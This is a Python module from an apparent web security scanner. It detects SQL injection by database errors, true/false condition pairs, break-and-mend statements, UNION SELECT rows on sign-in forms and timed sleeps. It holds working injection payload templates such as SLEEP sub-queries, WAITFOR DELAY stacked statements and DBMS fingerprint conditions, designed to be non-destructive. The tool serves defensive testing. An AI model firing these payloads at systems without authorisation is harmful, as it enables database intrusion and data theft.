"""SQL injection: database errors, true/false pairs and measured delays.

Techniques follow sqlmap, ghauri and Burp Scanner. The payloads here are written so that they
stay harmless if the value lands in an INSERT, UPDATE or DELETE:

* **No OR.** ``OR 1=1`` in the WHERE of an UPDATE or DELETE selects every row. Only ``AND`` is
  used: it can narrow what the original request touches, never widen it. ``||`` is avoided
  too, because MySQL reads it as OR.
* **No comment.** ``-- `` or ``#`` can cut off the rest of a WHERE clause (``UPDATE t SET a='x'-- WHERE
  id=3`` hits the whole table). Payloads close with the application's own quote instead. The one exception is
  ``UNION SELECT NULL-- ``: with the word UNION in it no UPDATE or DELETE parses, so there is nothing to cut short.
* **No wildcard in front of a write.** ``alice%`` in ``DELETE ... WHERE name LIKE 'alice'`` matches more rows, so
  the LIKE contexts are used only on requests that read (``may_widen``).
* **The value stays in front** (``7-0``, never ``18-11``): MySQL, PHP and parseInt read the leading number, and
  another number there would address another record.
* **Sleeps sit in an uncorrelated sub-query**, so they run once and not once per row.
* The only stacked statement (SQL Server has no sleep *expression*) is preceded by a hint that
  only T-SQL parses, and T-SQL rejects a whole batch when the remainder does not parse.

Uppercase ``AND`` is deliberate: XPath, which shares the quoting, accepts only lowercase.

Requests per insertion point without a finding (baselines are shared by all points of a request; three more answers
to the untouched request are learned once an input proves to matter): error 1, boolean usually 1-13 and at most 24, time
at most 11 when nothing is late. A hit adds at most 6, 18 and 20. A page that answers at random can cost the boolean check up to 27.
Repetitions because of noise are capped at 6, delays at 45 requests and 60 s (see ``raven/active/timing.py``).

Where no condition shows (an INSERT, a value printed as it came, ``asc``/``desc``), ``sqli.boolean`` checks whether the statement
breaks and mends: a generic error page is enough, no database text is needed. On a request that may write only doubled quotes,
an odd quote and, for MySQL, two strings side by side are used, all behind the whole value: they are text or do not parse.

``sqli.login`` is for sign-in forms that answer everything wrong, errors included, with the same page. It adds an empty row
(``UNION SELECT NULL,NULL``) with 1 to ``MAX_COLUMNS`` columns: no account is named, so nobody is signed in. At most 13 attempts.
SQLite has no sleep, so only these checks cover it. Not covered: second-order injection.
"""
from __future__ import annotations

import html
import itertools
import json
import re
import secrets
from dataclasses import replace
from typing import Callable, NamedTuple, Optional
from urllib.parse import quote, quote_plus, urlsplit

from ...analyzers.error_leak import scan_errors
from ..compare import MAX_COMPARE, Baseline, lines as _lines, normalise
from ..evidence import writes
from ..http import Req, Resp
from ..model import Check, CheckInfo, insertion_points
from ..registry import register
from ..timing import address, find, spellings

REFERENCES = (
    "https://portswigger.net/web-security/sql-injection",
    "https://owasp.org/www-community/attacks/SQL_Injection",
    "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
)
REMEDIATION = ("Pass the value as a bound parameter of a prepared statement. Identifiers and sort directions "
               "cannot be bound: map them through an allow-list.")
_NUMBER = re.compile(r"-?\d{1,15}(?:\.\d{1,6})?")
_NUMBERS = re.compile(r"\d{1,15}(?:,\d{1,15}){1,50}")
_READS = re.compile(r"log-?in|sign-?in|auth|session|search|query|find|filter|lookup", re.I)
_WRITES = re.compile(r"delete|remove|destroy|reset|forgot|update|\bedit|regist|sign-?up|unsubscribe", re.I)
_IDENT = re.compile(r"[A-Za-z_]\w{0,63}(?:\.\w{1,64})?")


def rnd() -> int:
    """Four random digits: short, and unlikely to occur in the page or its data."""
    return secrets.randbelow(9000) + 1000


def may_widen(req: Req) -> bool:
    """Whether a payload may match more records than the original value: only where the request just reads."""
    path = urlsplit(req.url).path
    return not _WRITES.search(path) and (
        not req.state_changing or (req.method == "POST" and (bool(_READS.search(path)) or not writes(req))))     # a GraphQL query


# ── comparing pages (also used by nosqli) ────────────────────────────────────

_ENCODINGS = (
    str, lambda s: html.escape(s), lambda s: html.escape(s).replace("&#x27;", "&#39;"),
    lambda s: html.escape(s).replace("&#x27;", "&#039;"), lambda s: html.escape(s, quote=False),
    lambda s: quote(s, safe=""), quote_plus, lambda s: json.dumps(s)[1:-1],
)


def unreflect(text: str, payload: str, value: str) -> str:
    """Undo plain and encoded echoes of ``payload``, so an echoing page reads as with ``value``."""
    pairs: dict = {}
    for enc in _ENCODINGS:
        pairs.setdefault(enc(payload), enc(value))
    for case, enc in itertools.product((str.lower, str.upper), _ENCODINGS):
        pairs.setdefault(case(enc(payload)), case(enc(value)))
        pairs.setdefault(enc(case(payload)), enc(case(value)))
    for sent in sorted(pairs, key=len, reverse=True):
        text = text.replace(sent, pairs[sent])
    return text


_GATEWAY = (502, 503, 504)
MAX_REPEATS = 6             # extra requests per check and insertion point for answers that noise may have changed


class Differ:
    """Answers "is this the same page as the untouched request?" for one insertion point.

    Pages change by themselves: a rotating banner, a notice shown to every tenth visitor, a gateway that fails now
    and then. What differs between two answers to *the same* request says nothing about the payload, so it is
    learned (``matters``, ``expect``) and left out of every comparison, the earlier ones included (``stands``).
    Leaving out more can only hide a difference, never make one."""

    def __init__(self, ctx, point, base: Baseline):
        self.ctx, self.point, self.base = ctx, point, base
        self.repeats, self.flaky = 0, set()         # statuses that one request got and its repetition did not
        self.junk: Optional[Resp] = None            # the answer to a value that selects nothing
        self.others: list = []                      # (answer, ordered) taken for another page

    @classmethod
    def learn(cls, ctx, point) -> Optional["Differ"]:
        base = ctx.baseline(point.request)
        if base is None:
            return None
        if any(s.status in _GATEWAY for s in base.samples):
            base = cls._more(ctx, point, base)
        if len(base.samples) < 2 or not base.stable_status or base.status >= 500 or base.status == 429:
            return None
        return cls(ctx, point, base)

    @staticmethod
    def _more(ctx, point, base: Baseline) -> Baseline:
        """Three more answers to the untouched request, shared by all its insertion points."""
        more = ctx.baseline(point.request, samples=3)
        samples = [*base.samples, *(more.samples if more else ())]
        return Baseline([s for s in samples if s.status not in _GATEWAY] or samples, base.reflected)

    def clean(self, resp: Resp, payload: str) -> Resp:
        where = resp.header("location")
        return replace(resp, body=unreflect(resp.body, payload, self.point.value),
                       headers={**resp.headers, "location": unreflect(where, payload, self.point.value)}
                       if where else resp.headers)

    def get(self, payload: str) -> Resp:
        return self.clean(self.ctx.send(self.point.build(payload)), payload)

    def same(self, resp: Resp, ordered: bool = False) -> bool:
        # Stricter than the Baseline ratio: on a long page a single line (a row, a counter) must count.
        if not self.base.same(resp, threshold=0.9):
            return False
        got, stable = _lines(normalise(resp.body)), self.base.stable
        changed = stable.difference(got) | (set() if self.base.noisy else set(got) - stable)
        if changed and len(resp.body) > MAX_COMPARE:
            changed -= {*got[-1:], *self.base.order[-1:]}             # cut in the middle of a line
        return not changed and (not ordered or self.base.order == [ln for ln in got if ln in stable])

    def matters(self, ask: Callable[[], Resp], ordered: bool = False) -> bool:
        """Whether the answer to a value that fits nothing shows that the page depends on the value."""
        junk = self.through(ask)
        if not junk.ok or junk.status == 429 or self.same(junk, ordered):
            return False
        self.base, self.junk = self._more(self.ctx, self.point, self.base), junk
        return self.base.stable_status and not self.same(junk, ordered)

    def through(self, ask: Callable[[], Resp]) -> Resp:
        """``ask()``, up to twice more when a gateway failed."""
        resp = ask()
        for _ in range(2):
            if resp.status not in _GATEWAY or self.repeats >= MAX_REPEATS:
                break
            self.repeats += 1
            failed, resp = resp.status, ask()
            if resp.status != failed:
                self.flaky.add(failed)
        return resp

    def _lost(self, resp: Resp) -> tuple:
        return resp.status, normalise(resp.header("location")), self.base.stable.difference(_lines(normalise(resp.body)))

    def expect(self, ask: Callable[[], Resp], want: bool, ordered: bool = False) -> Optional[Resp]:
        """The answer, when it is the original page (``want``) or is not. ``ask`` sends one and the same request.
        An unexpected other page is asked for again, unless it is the one a senseless value gets."""
        resp = self.through(ask)
        if not resp.ok or resp.status == 429:
            return None
        if self.same(resp, ordered) is want:
            if not want:
                self.others.append((resp, ordered))
            return resp
        if not want or self.repeats >= MAX_REPEATS or self.junk is not None and self._lost(resp) == self._lost(self.junk):
            return None
        self.repeats += 1
        again = self.through(ask)
        if again.ok and again.status != resp.status:
            self.flaky.add(resp.status)
            return again if self.same(again, ordered) else None
        self.base = self.base.without(resp, again)
        return again if again.ok and self.same(resp, ordered) and self.same(again, ordered) else None

    def stands(self) -> bool:
        """Whether every answer taken for another page still is one, after all that was learned about noise."""
        return all(r.status not in self.flaky and not self.same(r, ordered) for r, ordered in self.others)


class Proof(NamedTuple):
    true: str                    # payload that keeps the page
    false: str                   # payload that changes it
    response: Resp               # answer to ``false``
    why: str


class Unstable(Exception):
    """The page followed the condition for a while and then did not: it changes by itself."""


def prove(differ: Differ, render, *, ordered: bool = False, cond: str = "{}={}") -> Optional[Proof]:
    """Six true/false pairs with fresh numbers; None when the first ones disagree, ``Unstable`` later on.

    True must give the original page and false must not. The order is not periodic, so a load
    balancer alternating between two slightly different servers cannot imitate it.
    """
    shown, differ.others = {}, []
    for want in (True, False, False, True, True, False, False, False, True, True, False, True):
        a, b = rnd(), rnd()
        b = a if want else (b if b != a else a + 1)
        payload = render(cond.format(a, b))
        resp = differ.expect(lambda: differ.get(payload), want, ordered)
        if resp is None:
            if len(shown) == 2:
                raise Unstable
            return None
        shown.setdefault(want, (payload, resp))
    if differ.expect(lambda: differ.ctx.send(differ.point.request), True, ordered) is None or not differ.stands():
        raise Unstable
    diff = differ.base.differs(shown[False][1], threshold=1)
    return Proof(shown[True][0], shown[False][0], shown[False][1],
                 f"{diff.reason} {diff.detail}" if diff else "order of the rows")


# ── contexts ─────────────────────────────────────────────────────────────────

class Context(NamedTuple):
    """Where the value sits in the statement: ``{v}`` is the value, ``{c}`` a condition."""

    name: str
    template: str
    ordered: bool = False

    def render(self, value: str, cond: str) -> str:
        return self.template.replace("{c}", cond).replace("{v}", value)


NUMERIC = Context("numeric", "{v} AND {c}")
NUMERIC_CASE = Context("numeric expression", "(CASE WHEN {c} THEN {v} END)")     # in a list, a function, brackets
NUMERIC_LIST = Context("numeric list", "{v}) AND ({c}")
SINGLE = Context("single-quoted string", "{v}' AND {c} AND '5'='5")
LIKE = Context("LIKE pattern", "{v}%' AND {c} AND '5' LIKE '5")
LIKE_PAREN = Context("LIKE pattern in parentheses", "{v}%') AND {c} AND ('5' LIKE '5")
SINGLE_PAREN = Context("single-quoted string in parentheses", "{v}') AND {c} AND ('5'='5")
DOUBLE = Context("double-quoted string", '{v}" AND {c} AND "5"="5')
ORDER_BY = Context("ORDER BY expression", "(CASE WHEN {c} THEN {v} END)", ordered=True)


def numeric_contexts(value: str) -> list:
    return [NUMERIC, NUMERIC_CASE] if _NUMBER.fullmatch(value) else [NUMERIC_LIST] if _NUMBERS.fullmatch(value) else []


def sql_contexts(value: str, widen: bool = True) -> list:
    """Contexts to try; ``widen=False`` leaves out those that add a wildcard."""
    return [c for c in (SINGLE, LIKE, SINGLE_PAREN, LIKE_PAREN, DOUBLE) if widen or "%" not in c.template] + (
        [ORDER_BY] if _IDENT.fullmatch(value) else [])


# ── sqli.error ───────────────────────────────────────────────────────────────

# Messages that mean "the statement no longer parses". Type errors are left out on purpose:
# a correctly bound parameter also causes those.
_SYNTAX = tuple((name, re.compile(rx, re.I)) for name, rx in (
    ("MariaDB", r"corresponds to your MariaDB server version"),
    ("MySQL", r"You have an error in your SQL syntax"),
    ("PostgreSQL", r"syntax error at (?:or near|end of input)|unterminated quoted (?:string|identifier) at or near|SQLSTATE\[42601\]"),
    ("Microsoft SQL Server", r"Unclosed quotation mark (?:after|before) the character string|Incorrect syntax near"),
    ("Oracle", r"ORA-(?:00907|00911|00921|00923|00933|00936|01740|01756)\b|quoted string not properly terminated"
               r"|SQL command not properly ended"),
    ("SQLite", r'near "[^"\n]{1,80}": syntax error|unrecognized token: "'
               r'|(?:sqlite\w*|OperationalError|SQL logic error|General error: 1)\W[^\n]{0,40}?incomplete input\b'),
))
_SQL_TECH = {"MySQL", "PostgreSQL", "Microsoft SQL Server", "Oracle", "SQLite", "SQL"}
# Query languages inside a bound value (full-text search, JSON path), and data errors.
_OTHER = re.compile(r"tsquery|fts[345]\b|FTSQL|syntax error, unexpected|full-?text|jsonpath|unterminated string\b"
                    r"|duplicate|constraint|integrity|invalid input syntax|conversion failed|truncat", re.I)


class DbError(NamedTuple):
    dbms: str
    text: str
    syntax: bool


def db_error(resp: Resp) -> Optional[DbError]:
    """SQL error text in a response; a parse error is preferred over a general driver/ORM error."""
    body = html.unescape(resp.body[:200_000]).replace("\\u0022", '"').replace("\\u0027", "'").replace('\\"', '"')
    for dbms, rx in _SYNTAX:
        m = rx.search(body)
        if m:
            text = body[max(0, m.start() - 120): m.end() + 160]
            if not _OTHER.search(text):
                return DbError(dbms, " ".join(text.split())[:240], True)
    hits = [s for s in scan_errors(body) if s.detail.get("technology") in _SQL_TECH
            and s.detail.get("category") == "database-error" and not _OTHER.search(s.evidence)]
    if not hits:
        return None
    best = min(hits, key=lambda s: s.detail["technology"] == "SQL")
    tech = best.detail["technology"]
    return DbError("unknown (driver or ORM error)" if tech == "SQL" else tech, best.evidence[:240], False)


@register
class SqlError(Check):
    """An unbalanced quote causes a database error and a balanced value does not."""

    info = CheckInfo(
        id="sqli.error", title="SQL injection (database error)", severity="high", cwe="CWE-89",
        tags=("injection", "sqli"), model="sqlmap, Burp Scanner", remediation=REMEDIATION, references=REFERENCES)

    def run_point(self, ctx, point, baseline):
        value = point.value
        broken = point.append("'\"")
        resp = ctx.send(broken)
        err = db_error(resp)
        if err is None or db_error(baseline):
            return

        def fails(ending) -> bool:
            # The random digits matter: a search page that lists articles about SQL errors matches a bare
            # quote too, but finds nothing for a number nobody wrote.
            e = db_error(ctx.send(point.append(f"{rnd()}{ending}")))
            return e is not None and (e.syntax or not err.syntax)

        def clean(req) -> bool:
            r = ctx.send(req)
            e = db_error(r)
            return r.ok and (e is None or (err.syntax and not e.syntax))

        # (context, balanced ending, broken endings to repeat with). Outside a string the repeat uses
        # no quote, so a page that merely dislikes quotes does not count.
        plans = [("quoted string", "''\"\"", ("'", '"'))]
        if numeric_contexts(value):
            plans.append(("number", "-0", ("-0)",)))
        elif _IDENT.fullmatch(value):
            plans.append(("identifier", ",1", (",1)",)))
        plan = next((p for p in plans if clean(point.append(p[1]))), None)
        if plan is None:
            return
        context, suffix, endings = plan
        mark = next((e for e in endings if fails(e)), "")
        if not mark:
            return
        if context == "quoted string":
            suffix = mark * 2
        control = point.append(suffix)
        if not clean(control):
            return
        yield self.finding(
            url=broken.url, point=point, request=broken, response=resp,
            # A general driver error can also come from a query language inside a bound value.
            confidence="confirmed" if err.syntax else "firm",
            title=f"SQL injection in {point.name} (database error)", steps=[control],
            evidence=f"{err.dbms}: appending '\" and appending {mark} each cause a database error, appending the balanced "
                     f"{suffix} does not. Error: {err.text}",
            description="The value is part of the SQL text: an unbalanced quote breaks the statement.",
            detail={"dbms": err.dbms, "context": context, "broken_by": mark, "syntax_error": err.syntax})


# ── sqli.boolean ─────────────────────────────────────────────────────────────

# Conditions that are true on one DBMS and an error on the others.
_FINGERPRINTS = (
    ("MySQL/MariaDB", "CONNECTION_ID()=CONNECTION_ID()"), ("PostgreSQL", "PG_BACKEND_PID()=PG_BACKEND_PID()"),
    ("Microsoft SQL Server", "@@SPID=@@SPID"), ("SQLite", "SQLITE_VERSION()=SQLITE_VERSION()"),
    ("Oracle", "LNNVL(1=2)"),
)

# Statements that break and mend. Where the page is the same for every condition (the value is stored in a log, shown
# as it came, or is a sort direction) the statement can still be made invalid and valid again. ``good`` keeps the
# value as it is for the database, ``bad`` does not parse. ``{a}{b}`` is the value cut at a random place, ``{n}`` a random number.
# Other things that read quotes fail one of them: an application that counts or strips quotes and a shell do not skip the
# quote inside ``/*'*/``, and no language but SQL joins strings with the same operator and knows CASE. One good form
# always holds a number as the bad ones do: to a search that looks at words alone they are alike.

class Mend(NamedTuple):
    context: str
    dbms: str
    good: tuple
    bad: tuple
    even: str           # does not parse either, and is exactly as long as ``good[0]``: not the length decides


def _joined(dbms: str, plain: str, other: str, even: str = "{a}'1'{b}") -> Mend:
    return Mend("single-quoted string, any place", dbms, (plain, other), ("{a}'{n}{b}", "{a}'{n}'{b}"), even)


_JOINED = (_joined("MySQL/MariaDB", "{a}' '{b}", "{a}'/*'{n}*/ '{b}"), *(
    _joined(dbms, f"{{a}}'{op}'{{b}}", f"{{a}}'/*'*/{op}(CASE WHEN {{n}}={{n}} THEN '{{b}}' END){op}'", f"{{a}}'{'1 '[:len(op)]}'{{b}}")
    for op, dbms in (("||", "SQLite, PostgreSQL or Oracle"), ("+", "Microsoft SQL Server"))))
_NUMBER_MEND = Mend("number, any place", "unknown", ("(CASE WHEN {n}={n} THEN {v} END)", "{v}-(CASE WHEN {n}={n} THEN 0 END)"),
                    ("(CASE WHEN {n}={n} THEN {v})", "{v}-(CASE WHEN {n}={n} THEN 0)"), "(CASE WHEN {n}={n} THEN {v} EDN)")
# SQL Server refuses a constant in ORDER BY but takes a sub-query, Oracle the other way round.
_DIRECTIONS = tuple(Mend("sort direction", "unknown", (f"{{v}},{good}", f"{{v}}/*'*/,{good}"), (f"{{v}},{bad}", "{v} {n}"), f"{{v}},{even}")
                    for good, bad, even in (("(CASE WHEN {n}={n} THEN 1 END)", "(CASE WHEN {n}={n} THEN 1)", "(CASE WHEN {n}={n} THEN 1 EDN)"),
                                            ("(SELECT {n})", "(SELECT {n}", "(SELECT {n}(")))
# For requests that may write. The value stays whole and in front, and no operator joins anything, so no other record is reached.
# {t} is random text. A doubled quote is one quote of the text in SQL alone: a shell and other languages take ' ' just as well,
# and whoever counts quotes does too. Only MySQL joins two strings side by side; there the comment with the odd quote decides.
_WRITTEN = (Mend("single-quoted string, any place", "MySQL/MariaDB", ("{v}'/*'{n}*/ '{t}", "{v}''{t}"), ("{v}'{t}", "{v}'''{t}"), "{v}'/*'{n}*/1'{t}"),
            Mend("single-quoted string, any place", "unknown", ("{v}''{t}", "{v}''''{t}"), ("{v}'{t}", "{v}' '{t}"), "{v}'1{t}"))
_BLOCKED = (403, 406, 429)


def mends(value: str) -> list:
    return [*(_DIRECTIONS if value.lower() in ("asc", "desc") else ()), *([_NUMBER_MEND] if _NUMBER.fullmatch(value) else ()), *_JOINED]


def mend(differ: Differ, value: str, reads: bool = True) -> Optional[tuple]:
    """(Mend, Proof) when the statement breaks and mends four times each. ``mends`` is for requests that only read: ``||`` is
    OR on MySQL, and ``+`` turns a text into a number there."""
    def render(template, cut):
        return template.replace("{n}", str(rnd())).replace("{t}", "q" + secrets.token_hex(2)).replace("{a}", value[:cut]).replace(
            "{b}", value[cut:]).replace("{v}", value)

    def ask(payload):
        resp = differ.get(payload)              # what was written may come back as the database reads it
        return resp if reads else differ.clean(resp, re.sub(r"'/\*'\d+\*/ '", "", payload).replace("''", "'"))

    for plan in mends(value) if reads else _WRITTEN:
        differ.others = []
        # One that parses and one that does not are cut at the same places: what a page makes of the last letters is the same for both.
        cuts = [secrets.randbelow(len(value) - 1) + 1 if len(value) > 1 else 0 for _ in range(4)]
        turn = {True: iter(cuts), False: iter(cuts)}
        shown = render(plan.good[0], cuts[0])
        if differ.expect(lambda: ask(shown), True) is None:
            continue
        broken: list = []
        for want, n in ((False, 0), (False, 1), (True, 1), (False, 0), (True, 0), (True, 1), (False, 1), (True, 0), (False, 2)):
            payload = render((plan.good if want else (*plan.bad, plan.even))[n], next(turn[want], cuts[0]))
            resp = differ.expect(lambda: ask(payload), want)
            if resp is None or resp.status in _BLOCKED:
                return None
            if not want:
                broken.append((payload, resp))
                # Always the same error page: a page that depends on the text sent would show other things.
                if len(broken) > 2 and not Baseline([r for _, r in broken[:2]]).same(resp):
                    return None
        if differ.expect(lambda: differ.ctx.send(differ.point.request), True) is None or not differ.stands():
            return None
        payload, resp = broken[0]
        return plan, Proof(shown, payload, resp, f"status {resp.status}" if resp.status != differ.base.status else "another page")
    return None


@register
class SqlBoolean(Check):
    """The page follows the truth value of a condition placed in the parameter."""

    info = CheckInfo(
        id="sqli.boolean", title="SQL injection (boolean-based)", severity="high", cwe="CWE-89",
        tags=("injection", "sqli"), model="sqlmap, ghauri", remediation=REMEDIATION, references=REFERENCES)

    def run_point(self, ctx, point, baseline):
        value = point.value
        differ = Differ.learn(ctx, point)
        if differ is None:
            return
        # A value the page ignores (or casts to a number first) cannot show a difference.
        if not differ.matters(lambda: differ.get(f"{value}'\"{rnd()}"), ordered=True):
            return
        contexts = sql_contexts(value, may_widen(point.request))
        # 7-0 gives the page of 7 when something subtracts. MySQL also reads the *string* '7-0' as 7, so
        # the quoted contexts stay.
        numeric = numeric_contexts(value)
        if numeric and differ.expect(lambda: differ.get(f"{value}-0"), True):
            contexts = numeric + contexts
        for context in contexts:
            try:
                proof = prove(differ, lambda c, x=context: x.render(value, c), ordered=context.ordered)
            except Unstable:
                return
            if proof is None:
                continue
            dbms = next((name for name, cond in _FINGERPRINTS if differ.same(
                differ.get(context.render(value, cond)), context.ordered)), "unknown")
            request = point.build(proof.false)
            yield self.finding(
                url=request.url, point=point, request=request, response=proof.response, confidence="confirmed",
                title=f"SQL injection in {point.name} (boolean-based)",
                steps=[point.build(proof.true), point.request],
                evidence=f"6 of 6 random pairs agree: {proof.true!r} returns the original page, {proof.false!r} does "
                         f"not ({proof.why}). Context: {context.name}. DBMS: {dbms}.",
                description="A condition added to the value is evaluated by the database, so data can be "
                            "inferred one yes/no question at a time.",
                detail={"dbms": dbms, "context": context.name, "true": proof.true, "false": proof.false})
            return
        found = mend(differ, value, may_widen(point.request)) if differ.junk.status not in _BLOCKED else None
        if found:
            plan, proof = found
            sure, gaps = plan is not _WRITTEN[1], ["whether data can be read through this statement"]
            if not sure and point.kind not in ("header", "cookie") and differ.same(differ.get(f"{value}'\n'q{rnd()}")):
                plan, sure = plan._replace(dbms="PostgreSQL"), True         # only there a line break joins two strings and a space does not
            elif not sure:
                gaps.append("that the language is SQL: no operator of SQL was seen at work, and YAML for one doubles quotes as well")
            request = point.build(proof.false)
            yield self.finding(
                url=request.url, point=point, request=request, response=proof.response,
                confidence="confirmed" if sure else "firm",
                title=f"SQL injection in {point.name} (the statement breaks and mends)",
                steps=[point.build(proof.true), point.request],
                evidence=f"5 of 5 variants that keep the value but rewrite it in SQL, such as {proof.true!r}, return the original page; "
                         f"5 of 5 that do not parse, one of them as long as the first, such as {proof.false!r}, return one and the same other page ({proof.why}). "
                         f"Context: {plan.context}. DBMS: {plan.dbms}.",
                description="The value is part of the SQL text. The page does not show the result of a condition, so what can be "
                            "read or changed depends on the statement: time-based or out-of-band techniques come next.",
                detail={"dbms": plan.dbms, "context": plan.context, "true": proof.true, "false": proof.false,
                        "not_tested": gaps})


# ── sqli.login ───────────────────────────────────────────────────────────────

MAX_COLUMNS = 8
_PASSWORD_FIELD = re.compile(r"pass|pwd|\bpw\b|secret|\bpin\b", re.I)
_ACCOUNT_FIELD = re.compile(r"user|login|mail|account|name|\bid\b", re.I)


@register
class SqlLogin(Check):
    """A sign-in form that takes a row which the input itself adds to the result."""

    info = CheckInfo(
        id="sqli.login", title="SQL injection in a sign-in form", severity="high", cwe="CWE-89", risk="intrusive",
        tags=("injection", "sqli", "auth"), model="sqlmap (UNION)", remediation=REMEDIATION, references=REFERENCES)

    def run_point(self, ctx, point, baseline):
        names = [p.name for p in insertion_points(point.request)]
        if point.kind not in ("form", "json", "query") or not any(map(_PASSWORD_FIELD.search, names)) \
                or _PASSWORD_FIELD.search(point.name) or not _ACCOUNT_FIELD.search(point.name):
            return
        differ = Differ.learn(ctx, point)
        if differ is None or not differ.same(differ.get(f"{point.value}'\"{rnd()}")):
            return                                  # a visible reaction to quotes: the other checks see that better

        def row(columns):
            return f"{point.value}' UNION SELECT {','.join(['NULL'] * columns)}-- {rnd()}"

        def usual(columns) -> Optional[bool]:
            resp = differ.get(row(columns))
            return None if not resp.ok or resp.status in _BLOCKED else differ.same(resp)

        for n in range(1, MAX_COLUMNS + 1):
            payload = row(n)
            request, resp = point.build(payload), differ.get(payload)
            if not resp.ok or resp.status in _BLOCKED:
                return
            if differ.same(resp):
                continue
            # A lock after so many attempts is no row: the neighbours must still get the usual refusal.
            if [usual(n + 1), usual(n), usual(n + 2), usual(n)] != [True, False, True, False]:
                return
            yield self.finding(
                url=request.url, point=point, request=request, response=resp, confidence="confirmed",
                title=f"SQL injection in {point.name} (a row added to the sign-in query is accepted)",
                steps=[point.build(row(n + 1)), point.request],
                evidence=f"UNION SELECT with {n} NULL value{'s' * (n > 1)} changes the answer, three times (status {baseline.status} -> "
                         f"{resp.status}); with {n + 1} or {n + 2} it is the usual refusal.",
                description="The value is part of the SQL text of the sign-in query, and a row that the input adds is taken for an account. "
                            "Only an empty row was added: no account was named.",
                detail={"columns": n, "context": "single-quoted string", "not_tested": ["signing in as an account"]})
            return


# ── sqli.time ────────────────────────────────────────────────────────────────

SHORT, LONG = 2.0, 5.0           # seconds

_SLEEPS = {
    "MySQL/MariaDB": "(SELECT 5 FROM (SELECT SLEEP({d}))q)=5",
    "PostgreSQL": "(SELECT 5 FROM PG_SLEEP({d}))=5",
    "Oracle": "(SELECT DBMS_PIPE.RECEIVE_MESSAGE('q',{d}) FROM DUAL)=1",
}
# OPTION(KEEP PLAN) is a syntax error everywhere but in T-SQL, so no other database ever runs a
# statement that was cut short by the semicolon.
_STACKED = {NUMERIC: "{v} OPTION(KEEP PLAN);WAITFOR DELAY '0:0:{d}'",
            SINGLE: "{v}' OPTION(KEEP PLAN);WAITFOR DELAY '0:0:{d}"}


def delay_payloads(value: str) -> list:
    """(DBMS, context name, render(seconds)) in the order to try them."""
    out = []

    def add(context, *names):
        for name in names:
            out.append((name, context.name, lambda d, c=context, n=name: c.render(
                value, _SLEEPS[n].replace("{d}", f"{d:g}"))))
        if context in _STACKED:
            out.append(("Microsoft SQL Server", context.name, lambda d, c=context: _STACKED[c].replace(
                "{d}", f"{d:g}").replace("{v}", value)))

    if _NUMBER.fullmatch(value):
        add(NUMERIC, *_SLEEPS)
        add(SINGLE, *_SLEEPS)
        add(NUMERIC_CASE, *_SLEEPS)
    else:
        add(SINGLE, *_SLEEPS)
        add(SINGLE_PAREN, *_SLEEPS)
        if _IDENT.fullmatch(value):
            add(ORDER_BY, *_SLEEPS)
        add(DOUBLE, "MySQL/MariaDB")
    return out


@register
class SqlTime(Check):
    """The response is late by the time the payload asks the database to sleep."""

    info = CheckInfo(
        id="sqli.time", title="SQL injection (time-based)", severity="high", risk="intrusive", cwe="CWE-89",
        tags=("injection", "sqli"), model="sqlmap, ghauri", remediation=REMEDIATION, references=REFERENCES, exclusive=True)

    def run_point(self, ctx, point, baseline):
        fresh = spellings()
        plans = [((dbms, context, render), lambda s, render=render: ctx.send(point.build(render(fresh(s)))))
                 for dbms, context, render in delay_payloads(point.value)]
        hit = find(ctx, f"{self.info.id} {point.label()} {point.request.url}"[:200], plans, (SHORT, LONG), address(point.request))
        if hit is None:
            return
        (dbms, context, render), got = hit
        request = point.build(render(SHORT))
        yield self.finding(
            url=request.url, point=point, request=request, response=got.first, confidence="confirmed",
            title=f"SQL injection in {point.name} (time-based)",
            steps=[point.build(render(0)), point.build(render(LONG))],
            evidence=f"{dbms}: the delay follows the payload in {got.evidence()} Context: {context}.",
            description="The database executes a sleep placed in the value, so data can be inferred "
                        "from response times.",
            detail={"dbms": dbms, "context": context, **got.detail()})
